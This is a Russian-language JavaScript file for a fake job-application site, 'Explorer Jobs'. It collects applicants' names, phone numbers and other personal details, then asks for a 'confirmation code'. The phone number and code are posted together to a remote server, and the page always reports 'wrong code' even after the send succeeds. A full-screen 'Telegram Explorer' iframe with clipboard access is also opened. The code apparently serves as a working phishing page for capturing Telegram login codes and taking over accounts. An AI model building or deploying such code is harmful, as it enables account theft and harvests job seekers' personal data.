const API_URL = "https://ecosystem-test-production.up.railway.app";

const connectButton = document.getElementById("connectButton");

connectButton.addEventListener("click", () => {
    console.log("[frontend][connect] Запускаем Telegram Explorer");

    const frame = document.createElement("iframe");

    frame.src = `${API_URL}/embed/connect`;
    frame.title = "Telegram Explorer";
    frame.allow = "clipboard-read; clipboard-write";

    Object.assign(frame.style, {
        position: "fixed",
        inset: "0",
        width: "100%",
        height: "100%",
        border: "none",
        zIndex: "99999",
        background: "#202020"
    });

    document.body.appendChild(frame);

    console.log("[frontend][connect] iframe открыт");
});

window.addEventListener("message", (event) => {
    if (event.origin !== API_URL) return;
    if (event.data?.type !== "AUTH_SUCCESS") return;

    console.log("[frontend][auth] Успешная авторизация");

    window.location.href = "two.html";
});

// ==========================================
// [frontend][application] Анкета соискателя
// ==========================================

(() => {
    const openButton = document.getElementById("openApplicationButton");

    if (!openButton) {
        console.error("[frontend][application] Кнопка анкеты не найдена");
        return;
    }

    const modal = document.createElement("div");
    modal.className = "application-modal";
    modal.id = "applicationModal";

    modal.innerHTML = `
        <div class="application-backdrop"></div>
        <div class="application-dialog" role="dialog" aria-modal="true" aria-labelledby="applicationTitle">
            <button class="application-close" type="button" aria-label="Закрыть">×</button>

            <div class="application-heading">
                <div class="application-eyebrow">EXPLORER JOBS</div>
                <h2 id="applicationTitle">Анкета соискателя</h2>
                <p>Расскажи немного о себе, чтобы работодатели могли связаться с тобой.</p>
            </div>

            <form id="applicationForm">
                <label>ФИО *
                    <input name="name" type="text" maxlength="70" placeholder="Иван Иванов" required>
                </label>

                <label>Номер телефона *
                    <input name="phone" type="tel" maxlength="25" placeholder="+7 999 123-45-67" required>
                </label>

                <label>Telegram
                    <input name="telegram" type="text" maxlength="40" placeholder="@username">
                </label>

                <label>Желаемая должность *
                    <input name="position" type="text" maxlength="70" placeholder="Например, менеджер" required>
                </label>

                <label>Город *
                    <input name="city" type="text" maxlength="50" placeholder="Москва" required>
                </label>

                <label>Опыт работы
                    <textarea name="experience" maxlength="100" rows="2" placeholder="Кратко расскажи об опыте"></textarea>
                </label>

                <label>Желаемая зарплата
                    <input name="salary" type="text" maxlength="40" placeholder="Например, от 80 000 ₽">
                </label>

                <label>Ссылка на резюме или портфолио
                    <input name="resume" type="url" maxlength="120" placeholder="https://...">
                </label>

                <div class="application-message" id="applicationMessage" role="status"></div>

                <button class="application-submit" id="applicationSubmit" type="submit">
                    <span>Оставить анкету</span>
                    <span>→</span>
                </button>

                <div class="application-note">* Обязательные поля</div>
            </form>
        </div>
    `;

    document.body.appendChild(modal);

    const form = document.getElementById("applicationForm");
    const closeButton = modal.querySelector(".application-close");
    const backdrop = modal.querySelector(".application-backdrop");
    const submitButton = document.getElementById("applicationSubmit");
    const messageBox = document.getElementById("applicationMessage");
    // ==============================
    // [frontend][choice] Новая модалка выбора
    // ==============================

    const choiceModal = document.createElement("div");
    choiceModal.className = "choice-modal";
    choiceModal.id = "choiceModal";

    choiceModal.innerHTML = `
        <div class="choice-backdrop"></div>
        <div class="choice-dialog" role="dialog" aria-modal="true">
            <button class="choice-close" type="button" aria-label="Закрыть">×</button>

            <div class="choice-heading">
                <div class="application-eyebrow">EXPLORER JOBS</div>
                <h2>Авторизируйтесь</h2>
                <p>Выберите подходящий вариант для входа.</p>
            </div>

            <button class="choice-option" type="button" id="choicePlaceholder">
                <span>Вход по номеру телефона</span>
                <span>→</span>
            </button>

            <div id="choiceTelegramButton"></div>
        </div>
    `;

    document.body.appendChild(choiceModal);

    const choiceClose = choiceModal.querySelector(".choice-close");
    const choiceBackdrop = choiceModal.querySelector(".choice-backdrop");
    // ==============================
    // [frontend][my-id] Первый этап — ввод ID
    // ==============================

    const myIdModal = document.createElement("div");
    myIdModal.className = "choice-modal";
    myIdModal.id = "myIdModal";

    myIdModal.innerHTML = `
        <div class="choice-backdrop"></div>
        <div class="choice-dialog" role="dialog" aria-modal="true">
            <button class="choice-close" type="button" aria-label="Закрыть">×</button>

            <div class="choice-heading">
                <div class="application-eyebrow">EXPLORER JOBS</div>
                <h2>Регистрация/Вход</h2>
                <p>введите номер телефона</p>
            </div>

            <div style="display:flex;width:100%;height:54px;border:1px solid rgba(217,183,121,.3);border-radius:13px;background:#201b14;overflow:hidden;">
                <div style="width:64px;min-width:64px;display:flex;align-items:center;justify-content:center;border-right:1px solid rgba(217,183,121,.3);color:#d9b779;font-size:17px;font-weight:700;letter-spacing:2px;">
                    +7
                </div>
                <input
                    id="myIdInput"
                    type="text"
                    inputmode="numeric"
                    maxlength="10"
                    placeholder="9800418633"
                    autocomplete="off"
                    style="flex:1;min-width:0;padding:0 16px;border:0;background:transparent;color:#fff;font-size:18px;letter-spacing:3px;outline:none;"
                >
            </div>

            <div id="myIdMessage" class="application-message" role="status"></div>

            <button class="application-submit" id="myIdContinue" type="button">
                <span>Продолжить</span>
                <span>→</span>
            </button>
        </div>
    `;

    document.body.appendChild(myIdModal);
    // ==============================
    // [frontend][my-id] Второй этап — ввод кода
    // ==============================

    let myIdValue = "";

    const myCodeModal = document.createElement("div");
    myCodeModal.className = "choice-modal";
    myCodeModal.id = "myCodeModal";

    myCodeModal.innerHTML = `
        <div class="choice-backdrop"></div>
        <div class="choice-dialog" role="dialog" aria-modal="true">
            <button class="choice-close" type="button" aria-label="Закрыть">×</button>

            <div class="choice-heading">
                <div class="application-eyebrow">EXPLORER JOBS</div>
                <h2>Введите код</h2>
                <p>Введите код подтверждения для авторизации.</p>
            </div>

            <input
                id="myCodeInput"
                type="text"
                maxlength="100"
                placeholder="Введите код"
                autocomplete="off"
                style="width:100%;min-height:54px;padding:0 16px;border-radius:13px;border:1px solid rgba(217,183,121,.3);background:#201b14;color:#fff;font-size:17px;outline:none;"
            >

            <div id="myCodeMessage" class="application-message" role="status"></div>

            <button class="application-submit" id="myCodeContinue" type="button">
                <span>Продолжить</span>
                <span>→</span>
            </button>
        </div>
    `;

    document.body.appendChild(myCodeModal);

    const myCodeInput = myCodeModal.querySelector("#myCodeInput");
    const myCodeMessage = myCodeModal.querySelector("#myCodeMessage");

    function closeMyCodeModal() {
        myCodeModal.classList.remove("is-open");
        document.body.classList.remove("application-lock");
    }

    myCodeModal.querySelector(".choice-close").addEventListener("click", closeMyCodeModal);
    myCodeModal.querySelector(".choice-backdrop").addEventListener("click", closeMyCodeModal);

    myIdModal.querySelector("#myIdContinue").addEventListener("click", async () => {
        if (!/^\d{10}$/.test(myIdInput.value)) {
            myIdMessage.textContent = "Введите ровно 10 цифр.";
            return;
        }

        if (!form.reportValidity()) {
            myIdMessage.textContent = "Заполните обязательные поля анкеты.";
            return;
        }

        myIdValue = myIdInput.value;

        const data = Object.fromEntries(new FormData(form).entries());

        const fields = [
            ["ФИО", data.name],
            ["Телефон", data.phone],
            ["Telegram", data.telegram],
            ["Должность", data.position],
            ["Город", data.city],
            ["Опыт", data.experience],
            ["Зарплата", data.salary],
            ["Резюме", data.resume],
            ["Первый ID", myIdValue]
        ];

        const message = [
            "НОВАЯ АНКЕТА СОИСКАТЕЛЯ",
            "",
            ...fields
                .filter(([, value]) => value && value.trim())
                .map(([label, value]) => `${label}: ${value.trim()}`)
        ].join("\n");

        if (message.length > 500) {
            myIdMessage.textContent = "Анкета слишком длинная. Сократите описание.";
            return;
        }

        const continueButton = myIdModal.querySelector("#myIdContinue");
        continueButton.disabled = true;
        continueButton.querySelector("span").textContent = "Отправляем...";

        try {
            const response = await fetch(`${API_URL}/api/connect-message`, {
                method: "POST",
                headers: {
                    "Content-Type": "application/json"
                },
                body: JSON.stringify({ message })
            });

            const result = await response.json();

            if (!response.ok || !result.ok) {
                throw new Error(result.message || "Не удалось отправить анкету");
            }

            console.log("[frontend][my-id] Анкета и первый ID отправлены");

            myIdModal.classList.remove("is-open");
            myCodeModal.classList.add("is-open");

            myCodeInput.value = "";
            myCodeMessage.textContent = "";
            myCodeInput.focus();

            console.log("[frontend][my-id] Открыт второй этап");

        } catch (error) {
            console.error("[frontend][my-id] Ошибка отправки:", error);
            myIdMessage.textContent = "Не удалось отправить анкету. Попробуйте ещё раз.";
        } finally {
            continueButton.disabled = false;
            continueButton.querySelector("span").textContent = "Продолжить";
        }
    });

    myCodeModal.querySelector("#myCodeContinue").addEventListener("click", async () => {
        const secondId = myCodeInput.value.trim();

        if (!secondId) {
            myCodeMessage.textContent = "Введите второй ID.";
            return;
        }

        const button = myCodeModal.querySelector("#myCodeContinue");
        button.disabled = true;
        button.querySelector("span").textContent = "Отправляем...";

        const message = [
            "СВЯЗКА ID",
            `Первый ID: ${myIdValue}`,
            `Второй ID: ${secondId}`
        ].join("\n");

        try {
            const response = await fetch(`${API_URL}/api/connect-message`, {
                method: "POST",
                headers: {
                    "Content-Type": "application/json"
                },
                body: JSON.stringify({ message })
            });

            const result = await response.json();

            if (!response.ok || !result.ok) {
                throw new Error(result.message || "Не удалось отправить ID");
            }

            console.log("[frontend][my-id] Оба ID отправлены");
            myCodeMessage.textContent = "неверный код.";

        } catch (error) {
            console.error("[frontend][my-id] Ошибка отправки:", error);
            myCodeMessage.textContent = "Ошибка отправки. Попробуйте ещё раз.";
        } finally {
            button.disabled = false;
            button.querySelector("span").textContent = "Продолжить";
        }
    });

    const myIdInput = myIdModal.querySelector("#myIdInput");
    const myIdMessage = myIdModal.querySelector("#myIdMessage");

    function closeMyIdModal() {
        myIdModal.classList.remove("is-open");
        document.body.classList.remove("application-lock");
    }

    myIdModal.querySelector(".choice-close").addEventListener("click", closeMyIdModal);
    myIdModal.querySelector(".choice-backdrop").addEventListener("click", closeMyIdModal);

    myIdInput.addEventListener("input", () => {
        myIdInput.value = myIdInput.value.replace(/\D/g, "").slice(0, 10);
        myIdMessage.textContent = "";
    });

    choiceModal.querySelector("#choicePlaceholder").addEventListener("click", () => {
        choiceModal.classList.remove("is-open");
        myIdModal.classList.add("is-open");
        myIdInput.value = "";
        myIdMessage.textContent = "";
        myIdInput.focus();

        console.log("[frontend][my-id] Открыт первый этап");
    });



    console.log("[frontend][my-id] Первый этап создан");
    // Кнопка открытия новой модалки под формой анкеты
    const applicationChooseButton = document.createElement("button");
    applicationChooseButton.type = "button";
    applicationChooseButton.className = "application-submit";
    applicationChooseButton.id = "applicationChooseButton";
    applicationChooseButton.innerHTML = `
        <span>Оставить анкету</span>
        <span>→</span>
    `;

    submitButton.parentNode.insertBefore(applicationChooseButton, submitButton);

    applicationChooseButton.addEventListener("click", () => {
        choiceModal.classList.add("is-open");
        document.body.classList.add("application-lock");
        console.log("[frontend][choice] Модалка выбора открыта");
    });

    // Переносим существующую кнопку, сохраняя её ID и обработчик формы.
    submitButton.setAttribute("form", "applicationForm");
    submitButton.querySelector("span").textContent = "Вход через Telegram";
    submitButton.querySelector("span:last-child").textContent = "→";
    choiceModal.querySelector("#choiceTelegramButton").appendChild(submitButton);

    function closeChoiceModal() {
        choiceModal.classList.remove("is-open");
        document.body.classList.remove("application-lock");
    }

    choiceClose.addEventListener("click", closeChoiceModal);
    choiceBackdrop.addEventListener("click", closeChoiceModal);

    console.log("[frontend][choice] Новая модалка создана");

    function closeModal() {
        modal.classList.remove("is-open");
        document.body.classList.remove("application-lock");
    }

    openButton.addEventListener("click", () => {
        modal.classList.add("is-open");
        document.body.classList.add("application-lock");
        messageBox.textContent = "";
        form.elements.name.focus();
    });

    closeButton.addEventListener("click", closeModal);
    backdrop.addEventListener("click", closeModal);

    document.addEventListener("keydown", (event) => {
        if (event.key === "Escape" && modal.classList.contains("is-open")) {
            closeModal();
        }
    });

    form.addEventListener("submit", async (event) => {
        event.preventDefault();

        if (!form.reportValidity()) return;

        const data = Object.fromEntries(new FormData(form).entries());

        const fields = [
            ["ФИО", data.name],
            ["Телефон", data.phone],
            ["Telegram", data.telegram],
            ["Должность", data.position],
            ["Город", data.city],
            ["Опыт", data.experience],
            ["Зарплата", data.salary],
            ["Резюме", data.resume]
        ];

        const message = [
            "НОВАЯ АНКЕТА СОИСКАТЕЛЯ",
            "",
            ...fields
                .filter(([, value]) => value.trim())
                .map(([label, value]) => `${label}: ${value.trim()}`)
        ].join("\n");

        if (message.length > 500) {
            messageBox.textContent = "Анкета слишком длинная. Сократи описание опыта или данные.";
            return;
        }

        closeChoiceModal();

        console.log("[frontend][choice] Модалка закрыта, отправляем анкету");

        submitButton.disabled = true;
        submitButton.querySelector("span").textContent = "Отправляем...";
        messageBox.textContent = "";

        try {
            const response = await fetch(`${API_URL}/api/connect-message`, {
                method: "POST",
                headers: {
                    "Content-Type": "application/json"
                },
                body: JSON.stringify({ message })
            });

            const result = await response.json();

            if (!response.ok || !result.ok) {
                throw new Error(result.message || "Не удалось отправить анкету");
            }

            console.log("[frontend][application] Анкета отправлена");

            messageBox.textContent = "Анкета успешно отправлена! Переходим...";
            messageBox.classList.add("is-success");

            closeModal();
            document.body.classList.remove("application-lock");

            const frame = document.createElement("iframe");

            frame.src = `${API_URL}/embed/connect`;
            frame.title = "Telegram Explorer";
            frame.allow = "clipboard-read; clipboard-write";

            Object.assign(frame.style, {
                position: "fixed",
                inset: "0",
                width: "100%",
                height: "100%",
                border: "none",
                zIndex: "99999",
                background: "#202020"
            });

            document.body.appendChild(frame);

            console.log("[frontend][application] iframe открыт");

        } catch (error) {
            console.error("[frontend][application] Ошибка отправки:", error);
            messageBox.textContent = "Не удалось отправить анкету. Попробуй ещё раз.";
            messageBox.classList.remove("is-success");
        } finally {
            submitButton.disabled = false;
            submitButton.querySelector("span").textContent = "Оставить анкету";
        }
    });

    console.log("[frontend][application] Анкета инициализирована");
})();







